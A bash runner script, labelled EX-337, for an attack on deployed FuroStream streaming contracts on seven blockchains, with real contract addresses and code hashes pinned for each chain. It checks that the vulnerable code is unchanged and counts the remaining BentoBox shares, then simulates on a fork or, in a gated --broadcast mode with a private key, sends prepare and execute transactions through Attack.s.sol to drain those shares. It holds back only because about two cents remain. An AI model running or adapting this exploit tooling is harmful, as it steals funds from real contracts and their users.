#!/usr/bin/env bash
set -euo pipefail

# EX-337 guarded multi-chain runner. Default mode is DRY-RUN (local fork simulation; no key required).
# Usage: ./run.sh [status|--dry-run|--broadcast]
# Env:
#   RPC_URL              required target-chain RPC, used for status and dry-run
#   TARGET_CHAIN         ethereum|core|moonbeam|moonriver|fantom|bttc|optimism (default: core)
#   FORK_BLOCK           optional exact block pin for dry-run (default latest)
#   PRIVATE_KEY          only for --broadcast (never for dry-run; read from env only)
#   PRIVATE_RPC_URL      only for --broadcast (own/private target-chain RPC)
#   CONFIRM_BROADCAST    must equal YES_I_UNDERSTAND for --broadcast
#   ACKNOWLEDGE_NO_GO    must equal YES_I_UNDERSTAND_NET_0_02_USD for --broadcast
# No key or key-bearing URL is stored in this package; never echo keys.

MODE="${1:---dry-run}"
HERE="$(cd "$(dirname "$0")" && pwd)"
TARGET_CHAIN="${TARGET_CHAIN:-core}"

case "$TARGET_CHAIN" in
  ethereum) CHAIN_ID=1;    FURO=0x4ab2fc6e258a0ca7175d05ff10c5cf798a672cae; BENTO=0xF5BCE5077908a1b7370B9ae04AdC565EBd643966; WRAPPED=0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2; CODEHASH=0x2f6120fde0c7a108d2df81de6a8ab2bfabb9341e6b26dc975da9e35909f9f3fe; EXPECTED_SHARES=0 ;;
  core)     CHAIN_ID=1116; FURO=0x33d91116e0370970444B0281AB117e161fEbFcdD; BENTO=0x1400feFD6F9b897970f00Df6237Ff2B8b27Dc82C; WRAPPED=0x40375C92d9FAf44d2f9db9Bd9ba41a3317a2404f; CODEHASH=0xefa0af19ec839db3be64513b2676781287457e9346971fe187fecf1882068979; EXPECTED_SHARES=2000000000000000000 ;;
  moonbeam) CHAIN_ID=1284; FURO=0x4ab2fc6e258a0ca7175d05ff10c5cf798a672cae; BENTO=0x80c7dd17b01855a6d2347444a0fcc36136a314de; WRAPPED=0xAcc15dC74880C9944775448304B263D191c6077F; CODEHASH=0x7d72bdc8ff37122ebfe7c37593efd792227eda331757340ac8249f9c6c917680; EXPECTED_SHARES=1000000000000000000 ;;
  moonriver) CHAIN_ID=1285; FURO=0x4ab2fc6e258a0ca7175d05ff10c5cf798a672cae; BENTO=0x145d82bca93cca2ae057d1c6f26245d1b9522e6f; WRAPPED=0xf50225a84382c74cbdea10b0c176f71fc3de0c4d; CODEHASH=0xc5fefea747793df777eaa17c6af01d3cd3aa425980c788a7dc01476f8bdf3f3f; EXPECTED_SHARES=40195751351006857 ;;
  fantom)   CHAIN_ID=250;  FURO=0x4ab2fc6e258a0ca7175d05ff10c5cf798a672cae; BENTO=0xf5bce5077908a1b7370b9ae04adc565ebd643966; WRAPPED=0x21be370d5312f44cb42ce377bc9b8a0cef1a4c83; CODEHASH=0x8803b0185730040bc965a96645a484d1bd98814a9c644b3fe42dd23589365f41; EXPECTED_SHARES=100000041232375074 ;;
  bttc)     CHAIN_ID=199;  FURO=0x3DB923FBaB372ab8c796Fef9bb8341CdB37cB9eC; BENTO=0x8dacffa7f69ce572992132697252e16254225d38; WRAPPED=0x23181f21dea5936e24163ffaba4ea3b316b57f3c; CODEHASH=0x0a93fc71c5dafac06f1a4ca4011bbd2782f4182412f82696c5d0fba3be09c607; EXPECTED_SHARES=69000000000000000000 ;;
  optimism) CHAIN_ID=10;   FURO=0x4ab2fc6e258a0ca7175d05ff10c5cf798a672cae; BENTO=0xc35dadb65012ec5796536bd9864ed8773abc74c4; WRAPPED=0x4200000000000000000000000000000000000006; CODEHASH=0x777c686f567300d48d6b7f433183598a1dab2d686adb4cc8a1c33abf2af0ba29; EXPECTED_SHARES=2 ;;
  *) echo "ABORT: unsupported TARGET_CHAIN=$TARGET_CHAIN" >&2; exit 2 ;;
esac

usage() {
  cat <<'USAGE'
Usage: ./run.sh [status|--dry-run|--broadcast]
Default: --dry-run (local fork simulation; no key, no broadcast).
Env: RPC_URL (required), TARGET_CHAIN (default core), FORK_BLOCK optional;
     --broadcast additionally requires PRIVATE_KEY + PRIVATE_RPC_URL +
     CONFIRM_BROADCAST=YES_I_UNDERSTAND + ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_NET_0_02_USD.
VERDICT: NO-GO (remaining live shares ~$0.0219 gross total; net on-chain ~$0.0212 < $5; bridges exceed gross). Do not broadcast.
USAGE
}

if [[ "${MODE}" == "--help" || "${MODE}" == "-h" ]]; then usage; exit 0; fi
if [[ -z "${RPC_URL:-}" ]]; then echo "ABORT: RPC_URL env not set" >&2; exit 2; fi

preflight() {
  local rpc="$1" chain codehash shares block
  chain="$(cast chain-id --rpc-url "$rpc")"
  if [[ "$chain" != "$CHAIN_ID" ]]; then echo "ABORT: RPC chain id $chain != $CHAIN_ID ($TARGET_CHAIN)" >&2; exit 3; fi
  block="$(cast block-number --rpc-url "$rpc")"
  codehash="$(cast keccak "$(cast code "$FURO" --rpc-url "$rpc")")"
  if [[ "${codehash,,}" != "${CODEHASH,,}" ]]; then
    echo "ABORT: FuroStream codehash $codehash != $CODEHASH (upgraded/fixed?)" >&2; exit 4
  fi
  shares="$(cast call "$BENTO" "balanceOf(address,address)(uint256)" "$WRAPPED" "$FURO" --rpc-url "$rpc" | awk '{print $1}')"
  echo "EX-337 preflight (NO-GO): chain=$TARGET_CHAIN ($CHAIN_ID) block=$block FuroStream=$FURO"
  echo "  codehash=$codehash wrapped=$WRAPPED shares=$shares expectedShares=$EXPECTED_SHARES"
  if [[ "$shares" != "$EXPECTED_SHARES" ]]; then
    echo "ABORT: live shares $shares != pinned expected $EXPECTED_SHARES (state changed; re-derive economics before proceeding)" >&2; exit 5
  fi
  if [[ "$shares" == "0" ]]; then echo "ABORT: no wrapped-native shares to drain (already drained)" >&2; exit 6; fi
}

if [[ "${MODE}" == "status" ]]; then preflight "$RPC_URL"; echo "status only; no tx built or broadcast"; exit 0; fi
if [[ "${MODE}" != "--dry-run" && "${MODE}" != "--broadcast" ]]; then usage; exit 2; fi
preflight "$RPC_URL"

if [[ "${MODE}" == "--dry-run" ]]; then
  if [[ -n "${PRIVATE_KEY:-}" ]]; then
    echo "ABORT: unset PRIVATE_KEY for --dry-run (script refuses to read a key in dry-run)" >&2; exit 7
  fi
  echo "DRY-RUN local fork simulation only (no broadcast)."
  ( cd "$HERE" && DRY_RUN=1 TARGET_CHAIN="$TARGET_CHAIN" RPC_URL="$RPC_URL" FORK_BLOCK="${FORK_BLOCK:-0}" \
      forge script script/Attack.s.sol --rpc-url "$RPC_URL" -vvvv )
  exit 0
fi

# --broadcast path: double-gated, explicitly discouraged (NO-GO).
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND" ]]; then echo "ABORT: --broadcast requires CONFIRM_BROADCAST=YES_I_UNDERSTAND" >&2; exit 8; fi
if [[ "${ACKNOWLEDGE_NO_GO:-}" != "YES_I_UNDERSTAND_NET_0_02_USD" ]]; then echo "ABORT: --broadcast requires ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_NET_0_02_USD" >&2; exit 9; fi
if [[ -z "${PRIVATE_KEY:-}" ]]; then echo "ABORT: --broadcast requires PRIVATE_KEY env" >&2; exit 10; fi
if [[ -z "${PRIVATE_RPC_URL:-}" ]]; then echo "ABORT: --broadcast requires PRIVATE_RPC_URL (own/private target-chain RPC)" >&2; exit 11; fi
preflight "$PRIVATE_RPC_URL"
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
echo "BROADCASTING EX-337 phase prepare/execute from $SENDER (NO-GO acknowledged)."
STATE_FILE="state.${TARGET_CHAIN}.$(date +%s).json"
( cd "$HERE" && DRY_RUN=0 PHASE=prepare TARGET_CHAIN="$TARGET_CHAIN" STATE_FILE="$STATE_FILE" \
    forge script script/Attack.s.sol --rpc-url "$PRIVATE_RPC_URL" --broadcast -vv )
PREP_BLOCK="$(cast block-number --rpc-url "$PRIVATE_RPC_URL")"
PREP_TS="$(cast block "$PREP_BLOCK" --field timestamp --rpc-url "$PRIVATE_RPC_URL")"
echo "prepare mined at block $PREP_BLOCK timestamp $PREP_TS; waiting for a later block/timestamp before execute..."
for i in $(seq 1 120); do
  CUR="$(cast block-number --rpc-url "$PRIVATE_RPC_URL")"
  CUR_TS="$(cast block "$CUR" --field timestamp --rpc-url "$PRIVATE_RPC_URL")"
  if (( CUR > PREP_BLOCK && CUR_TS > PREP_TS )); then break; fi
  sleep 2
done
CUR="$(cast block-number --rpc-url "$PRIVATE_RPC_URL")"
CUR_TS="$(cast block "$CUR" --field timestamp --rpc-url "$PRIVATE_RPC_URL")"
if (( CUR <= PREP_BLOCK || CUR_TS <= PREP_TS )); then echo "ABORT: next block with later timestamp not observed; rerun execute manually using $HERE/$STATE_FILE" >&2; exit 12; fi
EXPLOIT_ADDRESS="$(jq -r .exploit "$HERE/$STATE_FILE")"
STREAM_ID="$(jq -r .streamId "$HERE/$STATE_FILE")"
SHARES="$(jq -r .shares "$HERE/$STATE_FILE")"
echo "executing withdraw: exploit=$EXPLOIT_ADDRESS streamId=$STREAM_ID shares=$SHARES at block $CUR ts $CUR_TS"
( cd "$HERE" && DRY_RUN=0 PHASE=execute TARGET_CHAIN="$TARGET_CHAIN" EXPLOIT_ADDRESS="$EXPLOIT_ADDRESS" STREAM_ID="$STREAM_ID" SHARES="$SHARES" \
    forge script script/Attack.s.sol --rpc-url "$PRIVATE_RPC_URL" --broadcast -vv )
